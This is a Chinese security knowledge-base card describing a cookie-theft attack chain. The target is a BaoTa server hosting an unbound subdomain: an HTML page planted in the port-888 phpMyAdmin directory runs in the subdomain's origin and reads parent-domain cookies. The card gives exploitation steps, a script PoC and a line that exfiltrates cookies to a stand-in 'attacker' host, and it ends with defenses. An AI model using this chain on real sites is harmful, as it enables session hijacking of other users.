---
id: web-generic-xss-subdomain-baota-888-phpmyadmin-dir-html-cookie-theft
title: 子域指向未绑定站点的宝塔服务器：在 888 端口 phpMyAdmin 目录投放 HTML，以子域源（Cookie 不区分端口）读取父域 domain Cookie
type: scenario
domain: web
path: web/generic/xss
technique: subdomain-unbound-baota-phpmyadmin-dir-static-html-cookie-port-agnostic
tags:
- xss
- cookie
- subdomain
- baota
- phpmyadmin
- port-agnostic-cookie
- recon
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1348
  verified_at: '2026-12-17T06:26:13+08:00'
  notes: 已对照原文全文与全部7张图片核对：宝塔“没有找到站点”页（img02）、8888 宝塔安全入口8位随机字符（img03）、/www/wwwroot/public/ 蚁剑文件列表（img04）、域名访问 test.php 404（img05）、888 端口 Forbidden（img06）、子域:888/phpmyadmin_xxxxxxxxx/test.html 弹 cookie 打码（img07）与正文一致；Cookie 作用域不含端口、IP 访问不带 cookie、域名:888 访问 phpmyadmin 路径可用均与原文一致。修正两处：原文 phpmyadmin 路径仅为打码占位 phpmyadmin_xxxxxxxxx（9个x），并无“8位随机”出处（8位是宝塔面板安全入口），已把正文 /phpmyadmin_<8位随机>/ 改为 /phpmyadmin_<随机>/；触发条件中无原文依据的“宝塔/数据库权限、phpMyAdmin 文件导入”改为“同机 ThinkPHP RCE 得到的 webshell”。domain=web 与 path 首段一致，无 CTF/比赛名、无 sources/source_url。被 reject 的 ThinkPHP 草稿与既有 web-php-framework-thinkphp-5x-call-user-func-filter-post-rce / -invokefunction-captcha-rce 同 sink，理由成立。
url: /docs/web/generic/xss/web-generic-xss-subdomain-baota-888-phpmyadmin-dir-html-cookie-theft/
draft: false
kb_aliases:
- 宝塔 888 phpmyadmin 目录 XSS
- 子域源托管 HTML 窃取 cookie
- cookie 不区分端口 子域 XSS
- 子域名劫持 宝塔
- 没有找到站点 子域名
---

## 一句话结论

子域 DNS 指向一台运行宝塔面板的服务器、但面板未把该域名绑定到任何站点（访问返回宝塔“没有找到站点”页）时，80 端口不可用并不代表子域源拿不到：同一服务器 888 端口内置的 phpMyAdmin（路径 `/phpmyadmin_<随机>/`，原文打码为 phpmyadmin_xxxxxxxxx）按任意 Host 提供页面，只要在 phpmyadmin 目录里放一个 HTML（需该机写权限，如其他漏洞 webshell），访问 `子域:888/phpmyadmin_<随机>/x.html` 即在该子域源执行 JS——Cookie 作用域不含端口，浏览器会把 `.xxx.com` 的 domain cookie 发给子域，从而读取/外带 cookie。

## 原理

- **未绑定子域的识别**：子域枚举发现 `xxxxxx.x.com`，访问显示宝塔“没有找到站点 / 您的请求在Web服务器中没有找到对应的站点！”——DNS 已指向该服务器，但宝塔面板里没有站点绑定此域名。
- **Cookie 的作用域与端口无关**：Cookie 由 domain + path 确定作用域，端口不参与。用 IP 访问（http://ip/test.php）浏览器不带 `*.xxx.com` cookie；用 `子域名` 访问（任意端口）则携带。因此要在子域源做 XSS，必须让内容从子域 Host 响应，而不是 IP。
- **888 端口 phpMyAdmin 目录作静态托管点**：宝塔面板 888 端口跑 phpMyAdmin，目录名 `phpmyadmin_<随机>`（原文通过同机 webshell 看到绝对路径）。用子域访问 `xxx.com/phpmyadmin_xxxxxxxxx/` 能正常跳到 phpMyAdmin 后台——说明 888 端口 vhost 对任意 Host 响应。把 test.html 放进该目录后，`子域名:888/phpmyadmin_xxxxxxxxx/test.html` 即可访问。
- **原文完整链**：子域枚举 → 宝塔“没有找到站点” → 反查 IP（腾讯云）、nmap 22/80/888/8888（8888 宝塔面板需安全入口、888 返回 403、80 默认站为 ThinkPHP 应用）→ 80 默认站 ThinkPHP 5.0.20 RCE 拿 webshell（/www/wwwroot/public/）→ IP 可访问 shell 但 IP 访问不带 cookie、域名访问 404（未绑定站）→ 无权限改宝塔面板页（/www/server/panel/ 不可写）→ 在 888 端口 phpMyAdmin 目录新建 test.html → `子域名:888/phpmyadmin_xxxxxxxxx/test.html` 弹 cookie。

## 触发条件

- 子域解析到宝塔面板服务器，面板未绑定该域名（或 80 端口无对应 vhost）；能确认 888 端口 phpMyAdmin 存在（默认路径 `phpmyadmin_<随机>`）。
- 攻击者对该 phpmyadmin 目录有写权限（原文为同机 ThinkPHP RCE 得到的 webshell）。
- 目标域存在非 HttpOnly 的 `.xxx.com` domain cookie（或需要以子域源发起同域请求）。
- 888 端口公网可达、未做 IP 白名单。

## 利用步骤

1. 子域枚举 → 访问子域见到宝塔“没有找到站点”页 → 反查 IP、扫 22/80/888/8888 端口（8888 宝塔面板安全入口、888 phpMyAdmin、80 默认站）。
2. 通过同机其他漏洞（原文 ThinkPHP 5.0.20 RCE）拿 webshell。
3. 确认 888 端口 phpMyAdmin 目录名（原文通过 webshell 读到 `phpmyadmin_xxxxxxxxx`）；验证 `子域名:888/phpmyadmin_xxxxxxxxx/` 能打开 phpMyAdmin。
4. 在该目录写 `test.html`：`<script>alert(document.cookie)</script>`（或外带 `fetch('//attacker/?'+document.cookie)`）。
5. 访问 `子域名:888/phpmyadmin_xxxxxxxxx/test.html`（可用 iframe 诱导/引受害者访问），浏览器对子域携带 `.xxx.com` cookie → 弹 cookie。

## PoC

```html
<!-- 写入 <宝塔>/phpmyadmin_<随机>/test.html -->
<script>alert(document.cookie)</script>
```

```text
访问：http://子域名:888/phpmyadmin_xxxxxxxxx/test.html
（Cookie 作用域不含端口，*.xxx.com 的 domain cookie 随请求发给子域，JS 可读 document.cookie）
```

原文未给出 cookie 明文（截图打码），以弹窗示意成功。未复测。

## 变体与关联

- 同类：其他面板/管理端口（宝塔 8888 面板静态资源、各类 8080/8443 管理端）只要对任意 Host 响应且目录可写，都能当“子域源静态托管点”。
- 关联：[[cloud-subdomain-takeover-dangling-cname-trafficmanager-register]]（经典 CNAME 悬空接管，本卡不是 CNAME 悬空，而是同机未绑定 vhost + 面板端口托管）；宝塔面板默认端口/phpMyAdmin 相关卡 [[web-php-bt-panel-phpmyadmin-unauth-direct-login]]（888 端口 phpMyAdmin 未授权登录，本卡的目录还有另一用途）。
- 关联：[[web-generic-xss-cookie-self-xss-subdomain-domain-cookie-escalation]]（子域与 domain cookie 的另一种利用：子域 XSS 写父域 cookie 放大 Self-XSS）。

## 检测与防御

- 防御：宝塔站点绑定域名并正确配置 vhost；888/8888 面板端口限制来源 IP 或关闭公网访问；phpMyAdmin 目录权限收紧。
- 防御：cookie 设置 HttpOnly + Secure + `__Host-`/`__Secure-` 前缀；清理无主/未绑定的子域 DNS 记录。
- 检测：对“没有找到站点”子域仍需完整资产排查（同 IP 其他端口/默认站）；关注 888 端口非 phpMyAdmin 正常请求的静态 html；监控子域来源的异常页面/脚本。
